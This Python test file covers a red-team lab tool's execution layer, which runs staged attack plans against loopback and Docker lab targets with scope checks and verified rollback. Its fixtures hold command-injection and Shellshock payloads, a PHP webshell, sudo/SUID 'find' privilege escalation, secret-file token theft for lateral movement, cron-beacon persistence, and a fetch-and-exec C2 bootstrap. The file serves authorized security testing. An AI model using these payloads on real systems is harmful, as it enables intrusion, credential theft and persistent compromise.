"""Redteam-lab 执行层行为测试。

这些测试只用 loopback 测试夹具；真正的 Docker 两节点靶场在人工 smoke 中验证。
"""

from __future__ import annotations

import hashlib
import json
import os
import subprocess
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


def plan_doc():
    return {
        "schema": "kara.redteam-plan/v1",
        "data_nature": "synthetic_lab",
        "source": "kara-redteam-lab",
        "plan_id": "lab-redteam-test-001",
        "targets": ["http://127.0.0.1:18088"],
        "c2": {"bind_host": "127.0.0.1", "callback_host": "127.0.0.1", "port": 0},
        "initial_access": {
            "kind": "http-command-injection",
            "session_id": "app",
            "session_role": "user",
            "url": "http://127.0.0.1:18088/ping",
            "method": "GET",
            "param": "host",
            "inject": "127.0.0.1; {command}",
        },
        "privilege_escalation": {
            "kind": "sudo-find",
            "from_session": "app",
            "to_session": "app-root",
            "sudo_bin": "/usr/bin/find",
        },
        "lateral_movement": {
            "kind": "http-master-token",
            "from_session": "app-root",
            "secret_path": "/app/config/secrets.json",
            "secret_key": "internal_token",
            "to_session": "internal",
            "to_role": "root",
            "expected_host": "kara-internal",
            "url": "http://kara-internal:9000/admin/exec",
            "token_param": "token",
            "command_param": "cmd",
        },
        "persistence": {
            "kind": "cron-beacon",
            "sessions": ["app-root", "internal"],
            "restart_timeout_seconds": 90,
        },
        "collection": [
            {"name": "root_id", "session": "app-root", "command": "id"},
            {"name": "root_flag", "session": "app-root", "command": "cat /root/flag"},
            {"name": "internal_flag", "session": "internal", "command": "cat /srv/flag"},
        ],
        "rollback": True,
    }


def seal(doc):
    out = dict(doc)
    body = {k: v for k, v in out.items() if k != "plan_sha256"}
    raw = (json.dumps(body, ensure_ascii=False, sort_keys=True, separators=(",", ":"),
                      allow_nan=False) + "\n").encode("utf-8")
    out["plan_sha256"] = hashlib.sha256(raw).hexdigest()
    return out


def upload_doc():
    doc = json.loads(json.dumps(plan_doc()))
    doc["plan_id"] = "lab-dvwa-upload-test-001"
    doc["targets"] = ["http://127.0.0.1:18091"]
    doc["c2"].update({
        "bind_host": "0.0.0.0", "callback_host": "host.docker.internal",
        "agent_kind": "go", "agent_path": "/opt/kara-agent",
    })
    doc["initial_access"] = {
        "kind": "http-file-upload",
        "session_id": "www",
        "session_role": "user",
        "url": "http://127.0.0.1:18091/vulnerabilities/upload/",
        "method": "POST",
        "file_field": "uploaded",
        "filename": "kara_cmd.php",
        "file_content": "<?php echo 'KARA_WEBSHELL_OK'; system($_GET['cmd']); ?>",
        "file_content_type": "application/x-php",
        "form_extra": {"Upload": "Upload", "MAX_FILE_SIZE": "100000"},
        "shell_url": "http://127.0.0.1:18091/hackable/uploads/kara_cmd.php",
        "shell_method": "GET",
        "command_param": "cmd",
        "command_location": "query",
        "remote_path": "/var/www/html/hackable/uploads/kara_cmd.php",
    }
    doc["privilege_escalation"] = {"kind": "none"}
    doc["lateral_movement"] = {"kind": "none"}
    doc["persistence"] = {"kind": "none"}
    doc["collection"] = [{"name": "id", "session": "www", "command": "id"}]
    doc["rollback"] = True
    return seal(doc)


class TestRedteamPlan(unittest.TestCase):
    def test_load_plan_accepts_private_lab(self):
        from vc import redteam
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "plan.json")
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(seal(plan_doc()), fh, ensure_ascii=False)
            plan = redteam.load_plan(p)
            self.assertEqual(plan["doc"]["plan_id"], "lab-redteam-test-001")
            self.assertEqual(plan["doc"]["privilege_escalation"]["kind"], "sudo-find")

    def test_load_plan_rejects_bad_hash_and_public_target(self):
        from vc import redteam
        from vc.campaign import CampaignError
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "plan.json")
            bad = seal(plan_doc())
            bad["plan_sha256"] = "0" * 64
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(bad, fh)
            with self.assertRaises(CampaignError):
                redteam.load_plan(p)
            public = plan_doc()
            public["targets"] = ["http://example.com:18088"]
            public["initial_access"]["url"] = "http://example.com:18088/ping"
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(seal(public), fh)
            with self.assertRaises(CampaignError):
                redteam.load_plan(p)

    def test_validate_plan_targets_requires_campaign_scope(self):
        from vc import redteam
        from vc.campaign import CampaignError
        plan = {"doc": seal(plan_doc())}
        redteam.validate_plan_targets(plan, ["127.0.0.1:18088"])
        with self.assertRaises(CampaignError):
            redteam.validate_plan_targets(plan, ["127.0.0.1:18089"])

    def test_load_plan_accepts_header_injection_go_agent_and_sudo_argv(self):
        from vc import redteam
        doc = json.loads(json.dumps(plan_doc()))
        doc["plan_id"] = "lab-redteam-shellshock-test"
        doc["targets"] = ["http://127.0.0.1:18089"]
        doc["c2"].update({"agent_kind": "go", "agent_path": "/opt/kara-agent"})
        doc["initial_access"] = {
            "kind": "http-command-injection", "session_id": "app",
            "session_role": "user", "url": "http://127.0.0.1:18089/victim.cgi",
            "method": "GET", "location": "header", "header_name": "User-Agent",
            "inject": "() { :;}; {command}",
        }
        doc["privilege_escalation"] = {
            "kind": "sudo-argv", "from_session": "app", "to_session": "app-root",
            "sudo_bin": "/usr/bin/env", "args": ["{agent}"],
        }
        doc["lateral_movement"] = {"kind": "none"}
        doc["persistence"] = {"kind": "none"}
        doc["collection"] = [{"name": "id", "session": "app", "command": "id"}]
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "plan.json")
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(seal(doc), fh, ensure_ascii=False)
            plan = redteam.load_plan(p)
            self.assertEqual(plan["doc"]["initial_access"]["location"], "header")
            self.assertEqual(plan["doc"]["privilege_escalation"]["kind"], "sudo-argv")
            self.assertEqual(plan["doc"]["c2"]["agent_kind"], "go")

    def test_load_plan_rejects_sudo_argv_without_agent_placeholder(self):
        from vc import redteam
        from vc.campaign import CampaignError
        doc = json.loads(json.dumps(plan_doc()))
        doc["privilege_escalation"] = {
            "kind": "sudo-argv", "from_session": "app", "to_session": "app-root",
            "sudo_bin": "/usr/bin/env", "args": ["/bin/true"],
        }
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "plan.json")
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(seal(doc), fh, ensure_ascii=False)
            with self.assertRaises(CampaignError):
                redteam.load_plan(p)


class TestRedteamUploadPlan(unittest.TestCase):
    def test_suid_escalation_plan_schema(self):
        from vc import redteam
        from vc.campaign import CampaignError

        doc = upload_doc()
        doc["privilege_escalation"] = {
            "kind": "suid-find", "from_session": "www", "to_session": "www-root",
            "suid_bin": "/usr/bin/find",
        }
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "plan.json")
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(seal(doc), fh, ensure_ascii=False)
            loaded = redteam.load_plan(p)
            self.assertEqual(loaded["doc"]["privilege_escalation"]["kind"], "suid-find")
        bad = json.loads(json.dumps(doc))
        bad["privilege_escalation"]["suid_bin"] = "/usr/bin/env"
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "plan.json")
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(seal(bad), fh, ensure_ascii=False)
            with self.assertRaises(CampaignError):
                redteam.load_plan(p)

    def test_load_plan_accepts_upload_webshell_and_rejects_bad_variants(self):
        from vc import redteam
        from vc.campaign import CampaignError

        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "plan.json")
            with open(p, "w", encoding="utf-8") as fh:
                json.dump(upload_doc(), fh, ensure_ascii=False)
            plan = redteam.load_plan(p)
            self.assertEqual(plan["doc"]["initial_access"]["kind"], "http-file-upload")
            self.assertEqual(plan["doc"]["initial_access"]["remote_path"],
                             "/var/www/html/hackable/uploads/kara_cmd.php")

        bad_cases = []
        bad = upload_doc()
        bad["initial_access"]["shell_url"] = "http://127.0.0.1:18092/hackable/uploads/kara_cmd.php"
        bad_cases.append(seal(bad))
        bad = upload_doc()
        bad["initial_access"]["remote_path"] = "relative/kara_cmd.php"
        bad_cases.append(seal(bad))
        bad = upload_doc()
        bad["initial_access"]["filename"] = "../kara_cmd.php"
        bad_cases.append(seal(bad))
        for doc in bad_cases:
            with tempfile.TemporaryDirectory() as d:
                p = os.path.join(d, "plan.json")
                with open(p, "w", encoding="utf-8") as fh:
                    json.dump(doc, fh, ensure_ascii=False)
                with self.assertRaises(CampaignError):
                    redteam.load_plan(p)

    def test_upload_multipart_and_shell_requests(self):
        from vc import redteam
        ia = upload_doc()["initial_access"]
        body, ctype = redteam._multipart_body(ia)
        self.assertIn("multipart/form-data; boundary=", ctype)
        self.assertIn('name="uploaded"; filename="kara_cmd.php"', body)
        self.assertIn("application/x-php", body)
        self.assertIn("KARA_WEBSHELL_OK", body)
        self.assertIn('name="MAX_FILE_SIZE"', body)
        req = redteam._req_for_upload(ia)
        self.assertEqual(req["method"], "POST")
        self.assertTrue(req["headers"]["Content-Type"].startswith(
            "multipart/form-data; boundary="))
        boundary = req["headers"]["Content-Type"].split("boundary=", 1)[1]
        self.assertIn(f"--{boundary}", req["body"])
        shell = redteam._req_for_shell(ia, "id; hostname")
        from urllib.parse import parse_qs, urlsplit
        self.assertEqual(shell["method"], "GET")
        self.assertEqual(parse_qs(urlsplit(shell["url"]).query)["cmd"], ["id; hostname"])


class TestRedteamInjectionVariants(unittest.TestCase):
    def test_header_injection_sets_named_header(self):
        from vc import redteam
        ia = {
            "url": "http://127.0.0.1:18089/victim.cgi", "method": "GET",
            "location": "header", "header_name": "User-Agent",
            "inject": "() { :;}; {command}",
        }
        req = redteam._req_for_injection(ia, "() { :;}; /opt/kara-agent")
        self.assertEqual(req["method"], "GET")
        self.assertEqual(req["url"], "http://127.0.0.1:18089/victim.cgi")
        self.assertEqual(req["headers"]["User-Agent"], "() { :;}; /opt/kara-agent")

    def test_form_injection_preserves_extra_fields_and_headers(self):
        from vc import redteam
        ia = {
            "url": "http://127.0.0.1:4280/vulnerabilities/exec/", "method": "POST",
            "location": "form", "param": "ip", "inject": "127.0.0.1; {command}",
            "form_extra": {"Submit": "Submit"},
            "headers": {"Cookie": "PHPSESSID=test; security=low"},
        }
        req = redteam._req_for_injection(ia, "127.0.0.1; id")
        self.assertEqual(req["method"], "POST")
        self.assertEqual(req["headers"]["Cookie"], "PHPSESSID=test; security=low")
        self.assertIn("application/x-www-form-urlencoded", req["headers"]["Content-Type"])
        from urllib.parse import parse_qsl
        pairs = parse_qsl(req["body"], keep_blank_values=True)
        self.assertIn(("ip", "127.0.0.1; id"), pairs)
        self.assertIn(("Submit", "Submit"), pairs)

    def test_go_agent_bootstrap_is_shell_script_without_python(self):
        from vc.redteam import RedteamC2, _bootstrap_command
        c2 = RedteamC2(bind_host="127.0.0.1", callback_host="127.0.0.1", port=0,
                       token="go-agent-test-token", agent_kind="go",
                       agent_path="/opt/kara-agent")
        code = c2.bootstrap_code("app", "user", pidfile="/tmp/a.pid")
        self.assertTrue(code.startswith("#!/bin/sh\n"))
        self.assertIn("/opt/kara-agent --base-url", code)
        self.assertNotIn("python", code.lower())
        self.assertIn("--pidfile", code)
        cmd = _bootstrap_command(c2, "app", "user")
        self.assertTrue(cmd.startswith("/usr/bin/nohup /opt/kara-agent --base-url"))
        self.assertNotIn("python", cmd.lower())


class TestRedteamRollback(unittest.TestCase):
    def test_rollback_paths_deletes_and_verifies_each_artifact(self):
        from vc import redteam
        calls = []

        class FakeC2:
            def run(self, sid, command, timeout=15):
                calls.append((sid, command))
                return {"ok": True, "stdout": "", "stderr": "", "rc": 0}

        artifacts = [
            {"session": "app", "path": "/tmp/.kara_agent_app-root.py"},
            {"session": "app-root", "path": "/etc/cron.d/kara-beacon-app-root"},
            {"session": "internal", "path": "/usr/local/bin/kara_beacon_internal.py"},
        ]
        result = redteam._rollback_paths(FakeC2(), artifacts)
        self.assertTrue(result["verified"])
        self.assertEqual(result["remaining"], [])
        self.assertEqual(result["removed"], [a["path"] for a in artifacts])
        self.assertTrue(any(sid == "app" and "rm -f" in cmd for sid, cmd in calls))
        self.assertTrue(any(sid == "app" and "test ! -e" in cmd for sid, cmd in calls))

    def test_rollback_paths_reports_still_present_artifact(self):
        from vc import redteam

        class PresentC2:
            def run(self, sid, command, timeout=15):
                if command.startswith("test ! -e"):
                    return {"ok": True, "stdout": "", "stderr": "", "rc": 1}
                return {"ok": True, "stdout": "", "stderr": "", "rc": 0}

        result = redteam._rollback_paths(
            PresentC2(), [{"session": "app", "path": "/tmp/.kara_agent_app-root.py"}])
        self.assertFalse(result["verified"])
        self.assertEqual(result["remaining"], ["/tmp/.kara_agent_app-root.py"])


class TestRedteamPlanExecutionRollback(unittest.TestCase):
    def test_run_plan_records_every_artifact_and_verifies_rollback(self):
        from vc import redteam

        class FakeC2:
            token = "fake-c2-token"
            bind_host = "127.0.0.1"
            callback_host = "127.0.0.1"
            port = 0

            def __init__(self, *args, **kwargs):
                self.sessions = {}
                self.files = {}

            def start(self):
                return self

            def stop(self):
                return None

            def bootstrap_url(self, sid, role="user"):
                return f"http://127.0.0.1:1/bootstrap/{sid}/{role}"

            def bootstrap_code(self, sid, role="user", pidfile=""):
                return f"CONFIG = {{'session_id': {sid!r}, 'role': {role!r}}}"

            def wait_session(self, sid, role=None, min_generation=1, timeout=10,
                             expected_host=None):
                if sid not in self.sessions:
                    self.sessions[sid] = {
                        "session_id": sid, "role": role or "user",
                        "host": "kara-internal" if sid == "internal" else "kara-app",
                        "user": "root" if role == "root" else "app",
                        "uid": 0 if role == "root" else 1000,
                        "pid": 100 + len(self.sessions), "generation": 1,
                    }
                return dict(self.sessions[sid])

            def snapshot_sessions(self):
                return [dict(s) for s in self.sessions.values()]

            def upload(self, sid, path, data, mode=None, timeout=10):
                self.files[(sid, path)] = data
                return {"ok": True, "stdout": "", "stderr": "", "rc": 0,
                        "timed_out": False}

            def stop_session(self, sid, timeout=5):
                if sid in self.sessions and sid != "app":
                    self.sessions[sid]["generation"] += 1
                    self.sessions[sid]["pid"] += 10
                return {"ok": True, "stdout": "", "stderr": "", "rc": 0,
                        "timed_out": False}

            def run(self, sid, command, timeout=15):
                if command == "id; sudo -n -l":
                    return {"ok": True, "rc": 0, "timed_out": False, "stderr": "",
                            "stdout": "NOPASSWD: /usr/bin/find"}
                if command == "command -v python3":
                    return {"ok": True, "rc": 0, "timed_out": False, "stderr": "",
                            "stdout": "/usr/local/bin/python3\n"}
                if command == "id -u":
                    return {"ok": True, "rc": 0, "timed_out": False, "stderr": "",
                            "stdout": "0\n"}
                if command.startswith("cat /app/config/secrets.json"):
                    return {"ok": True, "rc": 0, "timed_out": False, "stderr": "",
                            "stdout": '{"internal_token": "secret-test-value"}'}
                if command.startswith("rm -f") or command.startswith("test ! -e"):
                    return {"ok": True, "rc": 0, "timed_out": False, "stderr": "",
                            "stdout": ""}
                return {"ok": True, "rc": 0, "timed_out": False, "stderr": "",
                        "stdout": "uid=0(root)\n"}

        class FakeProber:
            def __init__(self, *args, **kwargs):
                pass

            def __call__(self, req):
                return {"status": 200, "body": "PING ok", "headers": {}}

            def close(self):
                return None

        result = redteam.run_redteam_plan(
            {"doc": seal(plan_doc())}, campaign=None, engine="fake",
            timeout=10, c2_factory=FakeC2, prober_factory=FakeProber)
        self.assertTrue(result["executed"])
        self.assertTrue(result["rollback_verified"])
        self.assertIn("/tmp/.kara_agent_app-root.py", result["rollback_details"]["removed"])
        self.assertEqual(len(result["rollback_details"]["remaining"]), 0)
        self.assertEqual(len(result["phases"]), 6)


class TestRedteamUploadExecution(unittest.TestCase):
    def test_run_upload_webshell_plan_records_rollback(self):
        from vc import redteam

        class FakeC2:
            token = "fake-upload-token"
            bind_host = "127.0.0.1"
            callback_host = "127.0.0.1"
            port = 0
            agent_kind = "go"
            agent_path = "/opt/kara-agent"
            base_url = "http://127.0.0.1:1"

            def __init__(self, *args, **kwargs):
                self.sessions = {}

            def start(self):
                return self

            def stop(self):
                return None

            def bootstrap_code(self, sid, role="user", pidfile=""):
                return "#!/bin/sh\n"

            def wait_session(self, sid, role=None, min_generation=1, timeout=10,
                             expected_host=None):
                if sid not in self.sessions:
                    self.sessions[sid] = {
                        "session_id": sid, "role": role or "user",
                        "host": "kara-dvwa", "user": "www-data", "uid": 33,
                        "pid": 200, "generation": 1,
                    }
                return dict(self.sessions[sid])

            def snapshot_sessions(self):
                return [dict(s) for s in self.sessions.values()]

            def stop_session(self, sid, timeout=5):
                self.sessions.pop(sid, None)
                return {"ok": True, "stdout": "", "stderr": "", "rc": 0}

            def run(self, sid, command, timeout=15):
                if command == "id":
                    stdout = "uid=33(www-data) gid=33(www-data)\n"
                else:
                    stdout = ""
                return {"ok": True, "rc": 0, "timed_out": False,
                        "stderr": "", "stdout": stdout}

        class FakeProber:
            last_requests = []
            last_kwargs = {}

            def __init__(self, *args, **kwargs):
                FakeProber.last_requests = []
                FakeProber.last_kwargs = dict(kwargs)

            def __call__(self, req):
                FakeProber.last_requests.append(req)
                return {"status": 200, "body": "ok", "headers": {}}

            def close(self):
                return None

        doc = upload_doc()
        progress_events = []
        result = redteam.run_redteam_plan(
            {"doc": doc}, campaign=None, engine="fake", timeout=10,
            c2_factory=FakeC2, prober_factory=FakeProber,
            progress=progress_events.append)
        self.assertTrue(result["executed"])
        self.assertTrue(result["rollback_verified"])
        started_phases = [e["phase"] for e in progress_events
                          if e.get("event") == "redteam_phase_start"]
        ended_phases = [e["phase"] for e in progress_events
                        if e.get("event") == "redteam_phase_end"]
        self.assertEqual(started_phases, ["initial_access", "privilege_escalation",
                                          "lateral_movement", "persistence",
                                          "collection", "rollback"])
        self.assertEqual(ended_phases, started_phases)
        self.assertIn("/var/www/html/hackable/uploads/kara_cmd.php",
                      result["rollback_details"]["removed"])
        self.assertIs(FakeProber.last_kwargs.get("follow_redirects"), False)
        self.assertEqual(len(FakeProber.last_requests), 2)
        upload_req, shell_req = FakeProber.last_requests
        self.assertEqual(upload_req["method"], "POST")
        self.assertIn("KARA_WEBSHELL_OK", upload_req["body"])
        self.assertIn("kara_cmd.php", upload_req["body"])
        self.assertIn("cmd=", shell_req["url"])
        phase = next(x for x in result["phases"] if x["name"] == "initial_access")
        self.assertEqual(phase["kind"], "http-file-upload")
        self.assertEqual(phase["upload_status"], 200)
        self.assertEqual(phase["shell_url"], doc["initial_access"]["shell_url"])
        self.assertTrue(any("上传" in f["title"] and "webshell" in f["title"]
                            for f in result["findings"]))


class TestRedteamC2(unittest.TestCase):
    def test_real_agent_registers_and_executes_command(self):
        from vc.redteam import RedteamC2
        c2 = RedteamC2(bind_host="127.0.0.1", callback_host="127.0.0.1", port=0,
                       token="test-token-redteam")
        c2.start()
        proc = None
        try:
            url = c2.bootstrap_url("agent1", role="user")
            code = "import urllib.request;exec(urllib.request.urlopen(%r).read())" % url
            proc = subprocess.Popen([sys.executable, "-c", code],
                                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            session = c2.wait_session("agent1", role="user", timeout=10)
            self.assertEqual(session["session_id"], "agent1")
            self.assertEqual(session["role"], "user")
            res = c2.run("agent1", "printf hello; printf err >&2; exit 3", timeout=10)
            self.assertEqual(res["stdout"], "hello")
            self.assertEqual(res["stderr"], "err")
            self.assertEqual(res["rc"], 3)
            self.assertFalse(res["timed_out"])
        finally:
            if proc is not None:
                try:
                    c2.stop_session("agent1", timeout=3)
                except Exception:
                    pass
                proc.terminate()
                try:
                    proc.wait(timeout=3)
                except Exception:
                    proc.kill()
            c2.stop()


if __name__ == "__main__":
    unittest.main()
